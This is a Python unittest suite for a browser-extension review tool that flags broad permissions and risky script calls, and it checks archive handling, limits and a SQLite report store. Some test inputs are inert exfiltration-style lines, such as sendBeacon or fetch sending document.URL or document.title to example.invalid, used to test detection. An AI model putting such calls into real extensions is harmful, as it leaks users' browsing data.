"""R2 acceptance and boundary checks using generated files and inert text."""

import json
import sqlite3
import struct
import subprocess
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest.mock import patch

from javascript_review import inspect_script
from manifest_input import MAX_BYTES
from review import review
from review_store import load, save

ROOT = Path(__file__).resolve().parents[1]
FIXTURES = ROOT / "tests" / "fixtures"
THEME = FIXTURES / "theme.json"
EXAMPLE = FIXTURES / "review.js"


class ReviewTests(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.folder = Path(temporary.name)
        self.db = self.folder / "records.sqlite"

    def manifest(self, **fields):
        path = self.folder / "manifest.json"
        data = {"name": "Demo", "version": "1.0", "manifest_version": 3}
        path.write_text(json.dumps({**data, **fields}))
        return path

    def cli(self, *args, code=0):
        p = subprocess.run([sys.executable, str(ROOT / "review.py"), *args],
                           capture_output=True, text=True, cwd=self.folder, timeout=10)
        self.assertEqual(p.returncode, code, p.stderr)
        self.assertNotIn("Traceback", p.stderr)
        if code == 2:
            self.assertEqual(p.stdout, "")
            return p.stderr
        return json.loads(p.stdout)

    def test_cookie_scope_pair(self):
        for hosts, count in [(["https://example.org/*"], 0), (["<all_urls>"] * 2, 1)]:
            data = review(self.manifest(permissions=["cookies"], host_permissions=hosts))
            self.assertEqual([x["rule"] for x in data["permissions"]], ["P01"] * count)

    def test_optional_and_requested_evidence(self):
        path = self.manifest(permissions=["scripting"], optional_permissions=["cookies"],
                             host_permissions=["https://*/*"])
        rules = review(path)["permissions"]
        self.assertEqual([(r["rule"], r["access"]) for r in rules],
                         [("P01", "optional"), ("P02", "requested")])
        self.assertEqual(rules[0]["evidence"][0]["field"], "optional_permissions")

    def test_mv2_optional_host(self):
        path = self.manifest(manifest_version=2, permissions=["cookies"],
                             optional_permissions=["<all_urls>"])
        rule, = review(path)["permissions"]
        self.assertEqual(rule["access"], "optional")

    def test_theme_and_scoped_control(self):
        data = review(THEME, [FIXTURES / "theme.js"])
        self.assertEqual(data["permissions"][0]["rule"], "P02")
        self.assertEqual(data["scripts"][0]["findings"], [])
        scoped = self.manifest(permissions=["scripting"], host_permissions=["https://example.org/*"])
        self.assertFalse(review(scoped)["permissions"])

    def test_content_matches_only(self):
        for value, count in [("https://example.org/*", 0), ("<all_urls>", 1)]:
            path = self.manifest(content_scripts=[{"matches": [value]}])
            rows = review(path)["permissions"]
            self.assertEqual([x["rule"] for x in rows], ["P03"] * count)

    def test_byte_ranges_recover_calls(self):
        source = EXAMPLE.read_bytes()
        item, = review(THEME, [EXAMPLE])["scripts"]
        self.assertEqual(item["file"], "review.js")
        self.assertEqual([(x["rule"], x["line"], x["byte_column"]) for x in item["findings"]],
                         [("J01", 3, 17), ("J02", 4, 3)])
        for x in item["findings"]:
            self.assertEqual(source[x["start_byte"]:x["end_byte"]].decode(), x["excerpt"])

    def test_utf8_columns(self):
        prefix = '/* 測試 */ '.encode()
        data = prefix + b'navigator.sendBeacon("https://example.invalid", document.URL)'
        item, = inspect_script("x.js", data)["findings"]
        self.assertEqual((item["rule"], item["byte_column"]), ("J02", len(prefix) + 1))

    def test_negative_syntax_cases(self):
        for text in [b'// fetch("https://example.invalid", {body: document.title})',
                     b'const note = "atob(quoted data)";',
                     b'atob("YWJj")', b'fetch("/local", {body: document.title})',
                     b'fetch("https://example.invalid", {body:"constant"})',
                     b'other.fetch("https://example.invalid", {body: document.title})',
                     b'window.atob("********************************")']:
            with self.subTest(text=text):
                item = inspect_script("test.js", text)
                self.assertEqual((item["status"], item["findings"]), ("parsed", []))

    def test_syntax_recovery_does_not_count_as_parsed(self):
        for code in [b"const x = ;", b"if (true) {", b"\xff"]:
            item = inspect_script("bad.js", code)
            self.assertEqual(item["status"], "failed")
            self.assertTrue(item["reason"])
            self.assertEqual(item["findings"], [])

    def test_declarations_never_open_local_files(self):
        path = self.manifest(background={"service_worker": "not-supplied.js"})
        (self.folder / "not-supplied.js").write_text("const x = 1")
        data = self.cli(path, code=3)
        self.assertEqual(data["status"], "incomplete")
        self.assertIn("not supplied", data["scripts"][0]["reason"])

    def test_archive_and_crx_never_extract_or_execute(self):
        payload = self.folder / "bundle.zip"
        with zipfile.ZipFile(payload, "w", compression=zipfile.ZIP_DEFLATED) as archive:
            archive.writestr("manifest.json", THEME.read_bytes())
            archive.writestr("nested/main.js", b'throw new Error("must never run");')
            archive.writestr("other.mjs", EXAMPLE.read_bytes())
        crx = self.folder / "bundle.crx"
        crx.write_bytes(b"Cr24" + struct.pack("<II", 3, 0) + payload.read_bytes())
        for path in [payload, crx]:
            result = self.cli(path)
            self.assertEqual([f["file"] for f in result["scripts"]], ["nested/main.js", "other.mjs"])
            self.assertEqual(len(result["scripts"][1]["findings"]), 2)
            self.assertFalse((self.folder / "nested").exists())

    def test_script_limits_and_other_successes(self):
        path = self.folder / "bundle.zip"
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("manifest.json", THEME.read_bytes())
            archive.writestr("big.js", b" " * (MAX_BYTES + 1))
            archive.writestr("broken.cjs", "const x = ;")
            archive.writestr("ok.js", EXAMPLE.read_bytes())
        result = self.cli(path, code=3)
        self.assertEqual(result["status"], "incomplete")
        self.assertEqual([i["status"] for i in result["scripts"]], ["failed", "failed", "parsed"])
        self.assertEqual(result["scripts"][1]["line"], 1)

    def test_no_scripts_and_missing_file(self):
        self.assertEqual(self.cli(THEME, code=3)["status"], "no_scripts")
        report = self.cli(THEME, "--script", "missing.js", code=3)
        self.assertEqual(report["scripts"][0]["status"], "failed")

    def test_limit_is_not_an_empty_success(self):
        with patch("javascript_review.MAX_NODES", 2):
            self.assertEqual(inspect_script("test.js", b"let x = 1")["status"], "failed")

    def test_store_versions_and_runs(self):
        for version in ["1.0", "1.0", "1.00"]:
            report = review(self.manifest(version=version), [EXAMPLE])
            run = save(self.db, "sample 'one'", report)
            self.assertEqual(load(self.db, run), {"sample_id": "sample 'one'",
                                                  "version": version, "report": report})
        db = sqlite3.connect(self.db)
        self.addCleanup(db.close)
        counts = [db.execute(f"SELECT COUNT(*) FROM {table}").fetchone()[0]
                  for table in ["samples", "versions", "reviews"]]
        self.assertEqual(counts, [1, 2, 3])
        self.assertEqual(db.execute("PRAGMA foreign_key_check").fetchall(), [])

    def test_cli_round_trip_including_failure(self):
        result = self.cli(THEME, "--script", EXAMPLE, "--script", "missing.js",
                          "--sample-id", "demo", "--db", "records.sqlite", code=3)
        saved = self.cli("--db", "records.sqlite", "--read", str(result.pop("run_id")))
        self.assertEqual(result, saved["report"])
        self.assertIn("Unknown review", self.cli("--db", self.db, "--read", "999", code=2))

    def test_reject_excess_script_declarations(self):
        path = self.manifest(background={"scripts": [f"{i}.js" for i in range(129)]})
        self.assertIn("too many", self.cli(path, code=2))

    def test_script_size_and_links(self):
        big = self.folder / "long.js"
        big.write_bytes(b" " * (MAX_BYTES + 1))
        link = self.folder / "pointer.js"
        link.symlink_to(EXAMPLE)
        result = review(THEME, [big, link])
        self.assertEqual(result["status"], "incomplete")
        self.assertEqual([r["status"] for r in result["scripts"]], ["failed", "failed"])

    def test_invalid_inputs(self):
        self.cli(self.manifest(content_scripts=["wrong"]), code=2)
        self.cli(self.manifest(content_scripts=[{"matches": 2}]), code=2)
        self.cli(THEME, "--db", self.db, code=2)
        self.cli(THEME, "--script", EXAMPLE, "--script", EXAMPLE, code=2)
        self.assertFalse(self.db.exists())
